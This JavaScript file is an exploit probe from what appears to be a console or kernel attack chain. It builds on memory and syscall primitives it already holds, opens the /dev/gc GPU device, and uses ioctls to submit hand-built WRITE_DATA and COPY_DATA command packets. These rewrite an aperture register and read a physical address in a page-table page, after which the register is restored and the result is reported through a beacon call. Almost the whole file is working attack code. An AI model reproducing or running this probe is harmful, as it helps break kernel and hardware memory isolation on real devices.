// probe354 — same single-stream aperture+read, HIGH=0x64e00 (~1.69 GiB at 4 KiB units).
// block0..4 = WRITE_DATA dst_sel=0 register {hdr,ctrl,reg=0x2986,addr_hi(forced,ignored),value}
// block5..10 = COPY_DATA TC/L2 {hdr,ctrl,src_lo,src_hi,dst=0x226e,dst_hi(forced,ignored)}
// HIGH=0x22000 is the kernel's own transient aperture value; LOW is fixed at 1.
// Then read PA 0x64de0004 (vmid0 PT page, high word of the not-present fill
// 0x40000000000000 -> 0x00004000? no: the dword at +4 is 0x00400000).
//   value 0x00400000 -> aperture is identity: GPU VA == PA (physical read works)
//   value 0xff00000  -> copy had no effect / read faulted softly
//   crash            -> the read faulted
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
const SRC_LO = 0x64de0004;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let v = 0, wr = -2, cl = -2, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function comboframe() {
  zero(F);
  // WRITE_DATA dst_sel=0: set 0x2986 = 0x22000
  write32(F + 0x30, 0xc0033700); // block0 hdr, count=3 (5 dw)
  write32(F + 0x34, 0x00100000); // block1 ctrl: dst_sel=0 | confirm
  write32(F + 0x38, 0x00002986); // block2 reg
  write32(F + 0x3c, 0x00000000); // block3 forced addr_hi (ignored for register)
  write32(F + 0x04, 0x00064e00); // block4 value (HIGH)
  // COPY_DATA TC/L2 src -> 0x226e
  write32(F + 0x08, 0xc0044000); // block5 hdr
  write32(F + 0x0c, 0x00100002); // block6 ctrl
  write32(F + 0x10, SRC_LO);     // block7 src_lo
  write32(F + 0x14, 0x00000000); // block8 src_hi
  write32(F + 0x18, 0x0000226e); // block9 dst reg
  write32(F + 0x1c, 0x00000000); // block10 forced dst_hi (ignored for register)
}
function restoreframe() {
  zero(F);
  write32(F + 0x30, 0xc0033700);
  write32(F + 0x34, 0x00100000);
  write32(F + 0x38, 0x00002986);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { comboframe(); return [FR('combo'), CL('close1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) return [RD('read'), { address: t.errno_fn, args: [], tag: 'errno' }];
  restoreframe();
  return [FR('restore'), CL('close2'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const pv = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = pv[1] === null ? -1 : Number(BigInt.asIntN(64, pv[1])); return false; }
  if (R === 1) { wr = pv[1] === null ? -2 : Number(BigInt.asIntN(64, pv[1])); cl = pv[2] === null ? -2 : Number(BigInt.asIntN(64, pv[2])); return false; }
  if (R === 2) { v = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, pv[pv.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P354', `fd=${fd}|combo=${wr},${cl}|pa64de0004=${h(v)}|e${e}`);
}
